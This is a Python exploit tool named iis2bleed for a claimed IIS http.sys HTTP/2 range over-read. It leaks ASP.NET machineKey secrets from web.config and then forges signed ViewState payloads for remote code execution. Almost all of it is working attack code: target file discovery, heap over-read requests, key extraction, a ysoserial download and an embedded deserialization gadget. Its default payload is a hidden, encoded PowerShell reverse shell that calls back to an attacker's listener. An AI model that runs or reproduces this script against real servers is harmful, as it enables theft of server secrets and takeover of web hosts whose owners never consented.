#!/usr/bin/env python3
"""
iis2bleed - CVE-2026-145705
HTTP/2 range over-read in http.sys -> machineKey leak -> ViewState RCE

https://iis2bleed.com
"""

import ssl
import socket
import struct
import re
import sys
import os
import hmac
import hashlib
import base64
import argparse
import random
import subprocess
import urllib.parse
import urllib.request

import h2.connection
import h2.config
import h2.events

YSOSERIAL_URL = (
    "https://github.com/pwntester/ysoserial.net/releases/download/"
    "v1.36/ysoserial-1dba9c4416ba6e79b6b262b758fa75e2ee9008e9.zip"
)

HMAC_ALGS = {
    "SHA1":       hashlib.sha1,
    "HMACSHA1":   hashlib.sha1,
    "SHA256":     hashlib.sha256,
    "HMACSHA256": hashlib.sha256,
    "SHA384":     hashlib.sha384,
    "HMACSHA384": hashlib.sha384,
    "SHA512":     hashlib.sha512,
    "HMACSHA512": hashlib.sha512,
}

YSO_ALG_NAMES = {
    "SHA1": "SHA1", "HMACSHA1": "SHA1",
    "SHA256": "HMACSHA256", "HMACSHA256": "HMACSHA256",
    "SHA384": "HMACSHA384", "HMACSHA384": "HMACSHA384",
    "SHA512": "HMACSHA512", "HMACSHA512": "HMACSHA512",
}

COMMON_VEHICLES = [
    "/favicon.ico",
    "/Content/Site.css",
    "/Content/bootstrap.css",
    "/Content/bootstrap.min.css",
    "/Scripts/jquery-3.6.0.min.js",
    "/Scripts/jquery-3.4.1.min.js",
    "/Scripts/jquery-3.3.1.min.js",
    "/Scripts/jquery-1.10.2.min.js",
    "/Scripts/bootstrap.min.js",
    "/Scripts/modernizr-2.8.3.js",
    "/scripts/jquery.min.js",
    "/scripts/bootstrap.min.js",
    "/css/site.css",
    "/css/bootstrap.min.css",
    "/js/site.js",
    "/lib/bootstrap/dist/css/bootstrap.min.css",
    "/lib/jquery/dist/jquery.min.js",
    "/bundles/jquery",
    "/bundles/bootstrap",
    "/iisstart.htm",
    "/iisstart.png",
    "/robots.txt",
    "/sitemap.xml",
    "/index.html",
    "/index.htm",
    "/default.htm",
]

DISCOVERY_PATHS = [
    "/Content/", "/Scripts/", "/css/", "/js/", "/lib/",
    "/assets/", "/static/", "/images/", "/img/", "/fonts/",
    "/dist/", "/media/", "/resources/", "/bundles/",
    "/Styles/", "/style/", "/script/",
]

VIEWSTATE_TEMPLATE = base64.b64decode(
    "/wEyyhEAAQAAAP////8BAAAAAAAAAAwCAAAASVN5c3RlbSwgVmVyc2lvbj00LjAuMC4w"
    "LCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODkF"
    "AQAAAIQBU3lzdGVtLkNvbGxlY3Rpb25zLkdlbmVyaWMuU29ydGVkU2V0YDFbW1N5c3Rl"
    "bS5TdHJpbmcsIG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJh"
    "bCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OV1dBAAAAAVDb3VudAhDb21w"
    "YXJlcgdWZXJzaW9uBUl0ZW1zAAMABgiNAVN5c3RlbS5Db2xsZWN0aW9ucy5HZW5lcmlj"
    "LkNvbXBhcmlzb25Db21wYXJlcmAxW1tTeXN0ZW0uU3RyaW5nLCBtc2NvcmxpYiwgVmVy"
    "c2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tleVRva2VuPWI3N2E1"
    "YzU2MTkzNGUwODldXQgCAAAAAgAAAAkDAAAAAgAAAAkEAAAABAMAAACNAVN5c3RlbS5Db2xs"
    "ZWN0aW9ucy5HZW5lcmljLkNvbXBhcmlzb25Db21wYXJlcmAxW1tTeXN0ZW0uU3RyaW5n"
    "LCBtc2NvcmxpYiwgVmVyc2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1Ymxp"
    "Y0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODldXQEAAAALX2NvbXBhcmlzb24DIlN5c3Rl"
    "bS5EZWxlZ2F0ZVNlcmlhbGl6YXRpb25Ib2xkZXIJBQAAABEEAAAAAgAAAAYGAAAAES9j"
    "IFlPVVJJTkpFQ1RIRVJFBgcAAAADY21kBAUAAAAiU3lzdGVtLkRlbGVnYXRlU2VyaWFs"
    "aXphdGlvbkhvbGRlcgMAAAAIRGVsZWdhdGUHbWV0aG9kMAdtZXRob2QxAwMDMFN5c3Rl"
    "bS5EZWxlZ2F0ZVNlcmlhbGl6YXRpb25Ib2xkZXIrRGVsZWdhdGVFbnRyeS9TeXN0ZW0u"
    "UmVmbGVjdGlvbi5NZW1iZXJJbmZvU2VyaWFsaXphdGlvbkhvbGRlci9TeXN0ZW0uUmVm"
    "bGVjdGlvbi5NZW1iZXJJbmZvU2VyaWFsaXphdGlvbkhvbGRlcgkIAAAACQkAAAAJCgAA"
    "AAQIAAAAMFN5c3RlbS5EZWxlZ2F0ZVNlcmlhbGl6YXRpb25Ib2xkZXIrRGVsZWdhdGVF"
    "bnRyeQcAAAAEdHlwZQhhc3NlbWJseQZ0YXJnZXQSdGFyZ2V0VHlwZUFzc2VtYmx5DnRh"
    "cmdldFR5cGVOYW1lCm1ldGhvZE5hbWUNZGVsZWdhdGVFbnRyeQEBAgEBAQMwU3lzdGVt"
    "LkRlbGVnYXRlU2VyaWFsaXphdGlvbkhvbGRlcitEZWxlZ2F0ZUVudHJ5BgsAAACwAlN5"
    "c3RlbS5GdW5jYDNbW1N5c3RlbS5TdHJpbmcsIG1zY29ybGliLCBWZXJzaW9uPTQuMC4w"
    "LjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4"
    "OV0sW1N5c3RlbS5TdHJpbmcsIG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1"
    "cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OV0sW1N5c3Rl"
    "bS5EaWFnbm9zdGljcy5Qcm9jZXNzLCBTeXN0ZW0sIFZlcnNpb249NC4wLjAuMCwgQ3Vs"
    "dHVyZT1uZXV0cmFsLCBQdWJsaWNLZXlUb2tlbj1iNzdhNWM1NjE5MzRlMDg5XV0GDAAA"
    "AEttc2NvcmxpYiwgVmVyc2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1Ymxp"
    "Y0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODkKBg0AAABJU3lzdGVtLCBWZXJzaW9uPTQu"
    "MC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0"
    "ZTA4OQYOAAAAGlN5c3RlbS5EaWFnbm9zdGljcy5Qcm9jZXNzBg8AAAAFU3RhcnQJEAAA"
    "AAQJAAAAL1N5c3RlbS5SZWZsZWN0aW9uLk1lbWJlckluZm9TZXJpYWxpemF0aW9uSG9s"
    "ZGVyBwAAAAROYW1lDEFzc2VtYmx5TmFtZQlDbGFzc05hbWUJU2lnbmF0dXJlClNpZ25h"
    "dHVyZTIKTWVtYmVyVHlwZRBHZW5lcmljQXJndW1lbnRzAQEBAQEAAwgNU3lzdGVtLlR5"
    "cGVbXQkPAAAACQ0AAAAJDgAAAAYUAAAAPlN5c3RlbS5EaWFnbm9zdGljcy5Qcm9jZXNz"
    "IFN0YXJ0KFN5c3RlbS5TdHJpbmcsIFN5c3RlbS5TdHJpbmcpBhUAAAA+U3lzdGVtLkRp"
    "YWdub3N0aWNzLlByb2Nlc3MgU3RhcnQoU3lzdGVtLlN0cmluZywgU3lzdGVtLlN0cmlu"
    "ZykIAAAACgEKAAAACQAAAAYWAAAAB0NvbXBhcmUJDAAAAAYYAAAADVN5c3RlbS5TdHJpbmcG"
    "GQAAACtJbnQzMiBDb21wYXJlKFN5c3RlbS5TdHJpbmcsIFN5c3RlbS5TdHJpbmcpBhoA"
    "AAAyU3lzdGVtLkludDMyIENvbXBhcmUoU3lzdGVtLlN0cmluZywgU3lzdGVtLlN0cmlu"
    "ZykIAAAACgEQAAAACAAAAAYbAAAAcVN5c3RlbS5Db21wYXJpc29uYDFbW1N5c3RlbS5T"
    "dHJpbmcsIG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwg"
    "UHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OV1dCQwAAAAKCQwAAAAJGAAAAAkW"
    "AAAACgs="
)

TEMPLATE_MARKER = b"/c YOURINJECTHERE"
LOS_HEADER = b"\xff\x01\x32"


def _encode_7bit(value):
    out = bytearray()
    while value >= 0x80:
        out.append((value & 0x7F) | 0x80)
        value >>= 7
    out.append(value)
    return bytes(out)


def _decode_7bit(data, offset):
    result = 0
    shift = 0
    while True:
        b = data[offset]
        result |= (b & 0x7F) << shift
        offset += 1
        shift += 7
        if not (b & 0x80):
            break
    return result, offset


def _patch_viewstate_cmd(cmd):
    new_arg = f"/c {cmd}".encode()

    bf_len, bf_start = _decode_7bit(VIEWSTATE_TEMPLATE, len(LOS_HEADER))
    bf_data = bytearray(VIEWSTATE_TEMPLATE[bf_start:bf_start + bf_len])

    marker_pos = bf_data.find(TEMPLATE_MARKER)
    if marker_pos < 0:
        raise RuntimeError("Command marker not found in template")

    old_len_size = len(_encode_7bit(len(TEMPLATE_MARKER)))
    new_len_encoded = _encode_7bit(len(new_arg))

    splice_start = marker_pos - old_len_size
    splice_end = marker_pos + len(TEMPLATE_MARKER)
    bf_data[splice_start:splice_end] = new_len_encoded + new_arg

    return LOS_HEADER + _encode_7bit(len(bf_data)) + bytes(bf_data)


def sign_viewstate(payload_bytes, validation_key_hex, generator_hex,
                   alg="SHA1", is_legacy=True, path=None, page_class=None):
    vk = bytes.fromhex(validation_key_hex)
    hash_func = HMAC_ALGS.get(alg.upper())
    if not hash_func:
        raise RuntimeError(f"Unsupported validation algorithm: {alg}")

    if is_legacy:
        modifier = struct.pack("<I", int(generator_hex, 16))
        mac = hmac.new(vk, payload_bytes + modifier, hash_func).digest()
    else:
        purpose = _build_purpose_string(path or "/", page_class or "")
        mac = _sp800_108_sign(vk, payload_bytes, purpose, hash_func)

    return base64.b64encode(payload_bytes + mac).decode()


def _build_purpose_string(path, page_class):
    return (
        "WebForms.HiddenFieldPageStatePersister.ClientState"
    )


def _sp800_108_sign(master_key, data, purpose, hash_func):
    label = purpose.encode("utf-8")
    context = b"\x00"
    dk = _sp800_108_derive(master_key, label, context, hash_func)
    return hmac.new(dk, data, hash_func).digest()


def _sp800_108_derive(key, label, context, hash_func, key_len=None):
    if key_len is None:
        key_len = hash_func().digest_size

    result = b""
    iterations = (key_len + hash_func().digest_size - 1) // hash_func().digest_size

    for i in range(1, iterations + 1):
        h = hmac.new(key, digestmod=hash_func)
        h.update(struct.pack(">I", i))
        h.update(label)
        h.update(b"\x00")
        h.update(context)
        h.update(struct.pack(">I", key_len * 8))
        result += h.digest()

    return result[:key_len]


def parse_webconfig(leaked_bytes):
    text = leaked_bytes.decode("utf-8", errors="replace")
    config = {}

    vk = re.search(r'validationKey="([^"]+)"', text)
    dk = re.search(r'decryptionKey="([^"]+)"', text)
    va = re.search(r'\bvalidation="([^"]+)"', text)
    da = re.search(r'\bdecryption="([^"]+)"', text)
    tf = re.search(r'targetFramework="([^"]+)"', text)
    vsenc = re.search(r'viewStateEncryptionMode="([^"]+)"', text)

    if not vk and not dk:
        vk = re.search(rb'validationKey="([^"]+)"', leaked_bytes)
        dk = re.search(rb'decryptionKey="([^"]+)"', leaked_bytes)
        va = re.search(rb'\bvalidation="([^"]+)"', leaked_bytes)
        da = re.search(rb'\bdecryption="([^"]+)"', leaked_bytes)
        tf = re.search(rb'targetFramework="([^"]+)"', leaked_bytes)
        vsenc = re.search(rb'viewStateEncryptionMode="([^"]+)"', leaked_bytes)
        decode = lambda m: m.group(1).decode() if m else None
    else:
        decode = lambda m: m.group(1) if m else None

    config["validationKey"] = decode(vk)
    config["decryptionKey"] = decode(dk)
    config["validation"] = decode(va) or "SHA1"
    config["decryption"] = decode(da) or "AES"
    config["targetFramework"] = decode(tf) or "4.0"
    config["viewStateEncryptionMode"] = decode(vsenc) or "Auto"

    if config["validationKey"] and "AutoGenerate" in config["validationKey"]:
        config["validationKey"] = None
        config["autoGenerate"] = True
    else:
        config["autoGenerate"] = False

    return config


class IIS2Bleed:
    def __init__(self, target, port=443, vehicle=None, verify_ssl=False):
        self.target = target
        self.port = port
        self.vehicle = vehicle
        self.verify_ssl = verify_ssl
        self.vehicle_size = None
        self.leaked_config = {}

    def _h2_connect(self):
        ctx = ssl.create_default_context()
        if not self.verify_ssl:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        ctx.set_alpn_protocols(["h2"])

        sock = socket.create_connection((self.target, self.port), timeout=10)
        tls = ctx.wrap_socket(sock, server_hostname=self.target)

        if tls.selected_alpn_protocol() != "h2":
            raise RuntimeError(
                f"Server did not negotiate HTTP/2 (got {tls.selected_alpn_protocol()})"
            )

        config = h2.config.H2Configuration(
            client_side=True, header_encoding="utf-8"
        )
        conn = h2.connection.H2Connection(config=config)
        conn.initiate_connection()
        tls.sendall(conn.data_to_send())

        return tls, conn

    def _h2_request(self, tls, conn, method, path, headers=None, body=None):
        hdrs = [
            (":method", method),
            (":path", path),
            (":authority", self.target),
            (":scheme", "https"),
        ]
        if headers:
            hdrs.extend(headers)

        stream_id = conn.get_next_available_stream_id()
        conn.send_headers(stream_id, hdrs, end_stream=(body is None))
        if body:
            conn.send_data(stream_id, body, end_stream=True)
        tls.sendall(conn.data_to_send())

        response_headers = {}
        response_data = b""
        done = False

        while not done:
            data = tls.recv(65535)
            if not data:
                break
            events = conn.receive_data(data)
            for event in events:
                if isinstance(event, h2.events.ResponseReceived):
                    for k, v in event.headers:
                        hk = k.decode() if isinstance(k, bytes) else k
                        hv = v.decode() if isinstance(v, bytes) else v
                        response_headers[hk] = hv
                elif isinstance(event, h2.events.DataReceived):
                    response_data += event.data
                    conn.acknowledge_received_data(
                        event.flow_controlled_length, event.stream_id
                    )
                elif isinstance(event, h2.events.StreamEnded):
                    done = True
                elif isinstance(event, h2.events.StreamReset):
                    done = True
            tls.sendall(conn.data_to_send())

        return response_headers, response_data

    def _h1_get(self, path):
        ctx = ssl.create_default_context()
        if not self.verify_ssl:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE

        sock = socket.create_connection((self.target, self.port), timeout=10)
        tls = ctx.wrap_socket(sock, server_hostname=self.target)

        req = f"GET {path} HTTP/1.1\r\nHost: {self.target}\r\nConnection: close\r\n\r\n"
        tls.sendall(req.encode())

        resp = b""
        while True:
            chunk = tls.recv(4096)
            if not chunk:
                break
            resp += chunk
        tls.close()

        header_end = resp.find(b"\r\n\r\n")
        headers_raw = resp[:header_end].decode(errors="replace")
        body = resp[header_end + 4:]
        status = int(headers_raw.split(" ")[1])
        return status, headers_raw, body

    def _h1_post(self, path, body):
        ctx = ssl.create_default_context()
        if not self.verify_ssl:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE

        sock = socket.create_connection((self.target, self.port), timeout=10)
        tls = ctx.wrap_socket(sock, server_hostname=self.target)

        req = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {self.target}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(body)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )
        tls.sendall(req.encode() + body)

        resp = b""
        while True:
            chunk = tls.recv(4096)
            if not chunk:
                break
            resp += chunk
        tls.close()

        header_end = resp.find(b"\r\n\r\n")
        headers_raw = resp[:header_end].decode(errors="replace")
        status = int(headers_raw.split(" ")[1])
        return status, headers_raw

    def _parse_multipart(self, data, content_type):
        m = re.search(r"boundary=([^\s;]+)", content_type)
        if not m:
            return [data]

        boundary = m.group(1).encode()
        parts = data.split(b"--" + boundary)
        result = []
        for part in parts:
            if part.strip() in (b"", b"--"):
                continue
            body_start = part.find(b"\r\n\r\n")
            if body_start >= 0:
                result.append(part[body_start + 4:].rstrip(b"\r\n"))
            else:
                result.append(part)
        return result

    def _extract_static_refs(self, html):
        refs = []
        for pattern in [
            rb'(?:src|href)\s*=\s*"([^"]+)"',
            rb"(?:src|href)\s*=\s*'([^']+)'",
        ]:
            for m in re.finditer(pattern, html, re.IGNORECASE):
                url = m.group(1).decode("utf-8", errors="replace")
                if url.startswith("http://") or url.startswith("https://"):
                    continue
                if url.startswith("//"):
                    continue
                if not url.startswith("/"):
                    url = "/" + url
                url = url.split("?")[0].split("#")[0]
                ext = url.rsplit(".", 1)[-1].lower() if "." in url else ""
                if ext in ("css", "js", "png", "jpg", "jpeg", "gif", "ico",
                           "svg", "woff", "woff2", "ttf", "eot", "htm",
                           "html", "xml", "txt", "bmp", "webp", "map"):
                    refs.append(url)
        seen = set()
        return [r for r in refs if not (r in seen or seen.add(r))]

    def _try_vehicle(self, path):
        try:
            status, _, body = self._h1_get(path)
            if status == 200 and len(body) >= 4096:
                return len(body)
        except Exception:
            pass
        return 0

    def find_vehicle(self, discover=False):
        if self.vehicle:
            return self.vehicle

        print("[*] Auto-detecting vehicle file...")

        candidates = []

        for page in ["/", "/default.aspx", "/index.aspx", "/default.htm",
                      "/home", "/Home/Index"]:
            try:
                status, _, body = self._h1_get(page)
                if status == 200:
                    refs = self._extract_static_refs(body)
                    if refs:
                        print(f"[*] Found {len(refs)} static references on {page}")
                        candidates.extend(refs)
                    break
            except Exception:
                continue

        candidates.extend(COMMON_VEHICLES)

        seen = set()
        for path in candidates:
            if path in seen:
                continue
            seen.add(path)
            size = self._try_vehicle(path)
            if size:
                print(f"[+] Found vehicle: {path} ({size} bytes)")
                self.vehicle = path
                return path

        if not discover:
            raise RuntimeError(
                "No suitable vehicle found (need static file >= 4096 bytes). "
                "Use -v to specify one, or --find-vehicle to enumerate."
            )

        print("[*] Running discovery scan for static files...")
        for base in DISCOVERY_PATHS:
            try:
                status, _, body = self._h1_get(base)
                if status == 200:
                    refs = self._extract_static_refs(body)
                    for ref in refs:
                        if ref in seen:
                            continue
                        seen.add(ref)
                        size = self._try_vehicle(ref)
                        if size:
                            print(f"[+] Found vehicle: {ref} ({size} bytes)")
                            self.vehicle = ref
                            return ref
                elif status == 403:
                    print(f"    {base} -> 403 (exists, contents hidden)")
            except Exception:
                continue

        raise RuntimeError(
            "No suitable vehicle found (need static file >= 4096 bytes). "
            "Use -v to specify one."
        )

    def step1_vehicle_size(self, discover=False):
        self.find_vehicle(discover=discover)
        print(f"[*] Step 1: Getting size of {self.vehicle}")
        status, _, body = self._h1_get(self.vehicle)
        if status != 200:
            raise RuntimeError(f"Vehicle returned {status}")

        self.vehicle_size = len(body)
        print(f"[+] Vehicle size: {self.vehicle_size} bytes")

        if self.vehicle_size < 4096:
            raise RuntimeError(
                f"Vehicle too small ({self.vehicle_size} < 4096). Risk of BSOD."
            )

        return self.vehicle_size

    def step2_cache_vehicle(self):
        print(f"[*] Step 2: Caching vehicle")
        for _ in range(2):
            self._h1_get(self.vehicle)

    def step3_cache_webconfig(self):
        print(f"[*] Step 3: Caching web.config via 8.3 name")
        for _ in range(2):
            status, _, _ = self._h1_get("/WEB~1.CON")
            print(f"    GET /WEB~1.CON -> {status}")

    def step4_safe_probe(self):
        print(f"[*] Step 4: Probing for stale range slot")
        range_header = f"bytes={self.vehicle_size}-,{self.vehicle_size - 1}-"
        cache_bust = f"{self.vehicle}?probe={random.randint(0, 0xFFFFFFFF)}"

        tls, conn = self._h2_connect()
        hdrs, _ = self._h2_request(
            tls, conn, "GET", cache_bust, headers=[("range", range_header)]
        )
        tls.close()

        ct = hdrs.get("content-type", "")
        if "multipart/byteranges" in ct:
            print(f"[+] Stale slot confirmed")
            return True
        else:
            print(f"[-] Stale slot not triggered")
            return False

    def step5_overread(self, offset):
        range_header = f"bytes={self.vehicle_size}-,{offset}-"
        cache_bust = f"{self.vehicle}?r={random.randint(0, 0xFFFFFFFF)}"

        tls, conn = self._h2_connect()
        hdrs, data = self._h2_request(
            tls, conn, "GET", cache_bust, headers=[("range", range_header)]
        )
        tls.close()

        status = hdrs.get(":status", "0")
        content_type = hdrs.get("content-type", "")

        if status != "206":
            return b""

        if "multipart/byteranges" in content_type:
            parts = self._parse_multipart(data, content_type)
            if len(parts) >= 2:
                leaked = parts[1]
                file_portion = self.vehicle_size - offset
                return leaked[file_portion:]
        return b""

    def leak_machinekey(self, discover=False):
        self.step1_vehicle_size(discover=discover)
        self.step2_cache_vehicle()
        self.step3_cache_webconfig()

        if not self.step4_safe_probe():
            print("[-] Target does not appear vulnerable")
            return {}

        windows = [256, 512, 1024, 2048, 4096, 6144, 8192, 10240, 12288]

        for window in windows:
            offset = self.vehicle_size - window
            if offset < 1:
                offset = 1
            print(f"[*] Reading heap: {window} byte window (offset={offset})")
            leaked = self.step5_overread(offset=offset)
            if not leaked:
                continue

            config = parse_webconfig(leaked)
            if config["validationKey"]:
                self.leaked_config = config
                vk = config["validationKey"]
                dk = config["decryptionKey"] or ""
                print(f"[+] validationKey: {vk[:16]}...{vk[-16:]}")
                print(f"[+] decryptionKey: {dk[:16]}...{dk[-16:]}")
                print(f"[+] validation:    {config['validation']}")
                print(f"[+] decryption:    {config['decryption']}")
                tf = config["targetFramework"]
                print(f"[+] targetFramework: {tf}")
                return config

            if config.get("autoGenerate"):
                print("[-] machineKey is set to AutoGenerate")
                print("[-] Keys are in the registry, not in web.config")
                print("[-] Over-read cannot recover auto-generated keys")
                return {}

        print("[-] machineKey not found in leaked bytes")
        return {}

    def get_viewstate_generator(self, page):
        print(f"[*] Fetching __VIEWSTATEGENERATOR from {page}")
        status, _, body = self._h1_get(page)
        if status != 200:
            raise RuntimeError(f"{page} returned {status}")

        m = re.search(
            rb'__VIEWSTATEGENERATOR[^>]*value="([0-9A-Fa-f]+)"',
            body
        )
        if m:
            gen = m.group(1).decode()
            print(f"[+] __VIEWSTATEGENERATOR: {gen}")
            return gen

        raise RuntimeError("Could not find __VIEWSTATEGENERATOR on the page")

    def forge_viewstate_builtin(self, cmd, validation_key, generator,
                                alg="SHA1", is_legacy=True):
        payload = _patch_viewstate_cmd(cmd)
        return sign_viewstate(
            payload, validation_key, generator,
            alg=alg, is_legacy=is_legacy
        )

    def forge_viewstate_ysoserial(self, cmd, validation_key, generator,
                                  alg="SHA1", is_legacy=True):
        ysoserial = self._find_ysoserial()
        if not ysoserial:
            return None

        yso_alg = YSO_ALG_NAMES.get(alg.upper(), alg)

        yso_cmd = [
            ysoserial, "-p", "ViewState",
            "-g", "TypeConfuseDelegate",
            "-c", cmd,
            f"--generator={generator}",
            f"--validationalg={yso_alg}",
            f"--validationkey={validation_key}",
        ]
        if is_legacy:
            yso_cmd.append("--islegacy")

        if sys.platform != "win32":
            yso_cmd = ["mono"] + yso_cmd

        try:
            result = subprocess.run(
                yso_cmd, capture_output=True, text=True, timeout=30
            )
            payload = result.stdout.strip()
            if payload and not payload.startswith("Unhandled"):
                return urllib.parse.unquote(payload)
        except (subprocess.TimeoutExpired, FileNotFoundError):
            pass

        return None

    def forge_viewstate(self, cmd, validation_key, generator,
                        alg="SHA1", is_legacy=True):
        print(f"[*] Forging ViewState (alg={alg}, legacy={is_legacy})")

        vs = self.forge_viewstate_ysoserial(
            cmd, validation_key, generator, alg=alg, is_legacy=is_legacy
        )
        if vs:
            print(f"[+] ViewState forged via ysoserial ({len(vs)} chars)")
            return vs

        if not is_legacy:
            print("[-] ysoserial required for non-legacy (.NET 4.5+) ViewState")
            print("[-] Built-in template only supports legacy mode")
            print("[-] Place ysoserial.exe in the current directory")
            sys.exit(1)

        print("[*] ysoserial unavailable or failed, using built-in template")
        vs = self.forge_viewstate_builtin(
            cmd, validation_key, generator, alg=alg, is_legacy=is_legacy
        )
        print(f"[+] ViewState forged via built-in template ({len(vs)} chars)")
        return vs

    def execute(self, viewstate, page):
        print(f"[*] POSTing forged ViewState to {page}")
        body = urllib.parse.urlencode({"__VIEWSTATE": viewstate}).encode()
        status, _ = self._h1_post(page, body)
        print(f"[*] Response: {status}")
        if status == 500:
            print("[+] HTTP 500 - ViewState deserialized (command executed)")
            return True
        elif status == 200:
            print("[+] HTTP 200 - page rendered (command may have executed)")
            return True
        else:
            print(f"[-] Unexpected status {status}")
            return False

    def _find_ysoserial(self):
        candidates = [
            os.path.join(os.getcwd(), "ysoserial.exe"),
            os.path.join(os.path.dirname(os.path.abspath(__file__)), "ysoserial.exe"),
        ]
        for c in candidates:
            if os.path.isfile(c):
                return c
        return None

    def download_ysoserial(self):
        if self._find_ysoserial():
            return True

        print(f"[*] Downloading ysoserial.exe...")
        zip_path = os.path.join(os.getcwd(), "ysoserial.zip")
        try:
            urllib.request.urlretrieve(YSOSERIAL_URL, zip_path)
            import zipfile
            with zipfile.ZipFile(zip_path, "r") as zf:
                for name in zf.namelist():
                    if name.endswith(".exe") or name.endswith(".dll"):
                        zf.extract(name, os.getcwd())
            os.unlink(zip_path)
            print(f"[+] ysoserial.exe downloaded")
            return True
        except Exception as e:
            print(f"[-] Failed to download ysoserial: {e}")
            return False


def main():
    parser = argparse.ArgumentParser(
        description="iis2bleed - CVE-2026-145705"
    )
    parser.add_argument("target", help="Target hostname or IP")
    parser.add_argument("--lhost", help="Listener IP for reverse shell")
    parser.add_argument(
        "--lport", type=int, default=4444,
        help="Listener port for reverse shell (default: 4444)"
    )
    parser.add_argument(
        "-p", "--port", type=int, default=443,
        help="Target HTTPS port (default: 443)"
    )
    parser.add_argument(
        "-v", "--vehicle", default=None,
        help="Static file for over-read vehicle (auto-detected if omitted)"
    )
    parser.add_argument(
        "--page", default="/default.aspx",
        help="Target .aspx page (default: /default.aspx)"
    )
    parser.add_argument(
        "--leak-only", action="store_true",
        help="Only leak machineKey, skip RCE"
    )
    parser.add_argument(
        "--cmd", help="Custom command instead of reverse shell"
    )
    parser.add_argument(
        "--validation-key", help="Skip leak, use this validationKey"
    )
    parser.add_argument(
        "--decryption-key", help="Skip leak, use this decryptionKey"
    )
    parser.add_argument(
        "--alg", default=None,
        help="Force validation algorithm (SHA1, SHA256, etc.)"
    )
    parser.add_argument(
        "--find-vehicle", action="store_true",
        help="Enumerate common static directories to find a vehicle file"
    )

    args = parser.parse_args()

    if not args.leak_only and not args.cmd and not args.lhost:
        parser.error("--lhost is required (or use --cmd or --leak-only)")

    exploit = IIS2Bleed(
        args.target, port=args.port, vehicle=args.vehicle
    )

    print(f"[*] iis2bleed - CVE-2026-145705")
    print(f"[*] Target: https://{args.target}:{args.port}")
    print()

    if args.validation_key:
        config = {
            "validationKey": args.validation_key,
            "decryptionKey": args.decryption_key or "",
            "validation": args.alg or "SHA1",
            "targetFramework": "4.0",
            "viewStateEncryptionMode": "Auto",
        }
        print(f"[*] Using provided machineKey")
    else:
        config = exploit.leak_machinekey(discover=args.find_vehicle)
        if not config.get("validationKey"):
            print("[-] Failed to leak machineKey")
            sys.exit(1)

    vk = config["validationKey"]
    dk = config.get("decryptionKey", "")
    alg = args.alg or config.get("validation", "SHA1")
    tf = config.get("targetFramework", "4.0")

    if alg.upper() not in HMAC_ALGS:
        print(f"[-] Unsupported validation algorithm: {alg}")
        print(f"[-] Supported: {', '.join(HMAC_ALGS.keys())}")
        sys.exit(1)

    try:
        tf_major = int(tf.split(".")[0])
        tf_minor = int(tf.split(".")[1]) if "." in tf else 0
    except (ValueError, IndexError):
        tf_major, tf_minor = 4, 0

    is_legacy = tf_major < 4 or (tf_major == 4 and tf_minor < 5)

    vsenc = config.get("viewStateEncryptionMode", "Auto")
    if vsenc.lower() == "always":
        print("[!] WARNING: viewStateEncryptionMode=Always detected")
        print("[!] ViewState is encrypted - payload will likely fail")
        print("[!] Encrypted ViewState requires decryptionKey + different format")

    print()
    print(f"[+] machineKey:")
    print(f"    validationKey={vk}")
    print(f"    decryptionKey={dk}")
    print(f"    validation={alg}")
    print(f"    targetFramework={tf} ({'legacy' if is_legacy else '4.5+ (purpose strings)'})")
    print()

    if args.leak_only:
        sys.exit(0)

    generator = exploit.get_viewstate_generator(args.page)

    if args.cmd:
        cmd = args.cmd
    else:
        ps = (
            f"$c=New-Object Net.Sockets.TCPClient('{args.lhost}',{args.lport});"
            f"$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};"
            f"while(($i=$s.Read($b,0,$b.Length)) -ne 0)"
            f"{{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
            f"$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';"
            f"$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);"
            f"$s.Flush()}};$c.Close()"
        )
        cmd = (
            f"powershell -nop -w hidden -enc "
            f"{base64.b64encode(ps.encode('utf-16-le')).decode()}"
        )

    exploit.download_ysoserial()
    viewstate = exploit.forge_viewstate(
        cmd, vk, generator, alg=alg, is_legacy=is_legacy
    )
    exploit.execute(viewstate, args.page)

    if not args.cmd:
        print(f"\n[*] Catch the shell: nc -lvnp {args.lport}")


if __name__ == "__main__":
    main()
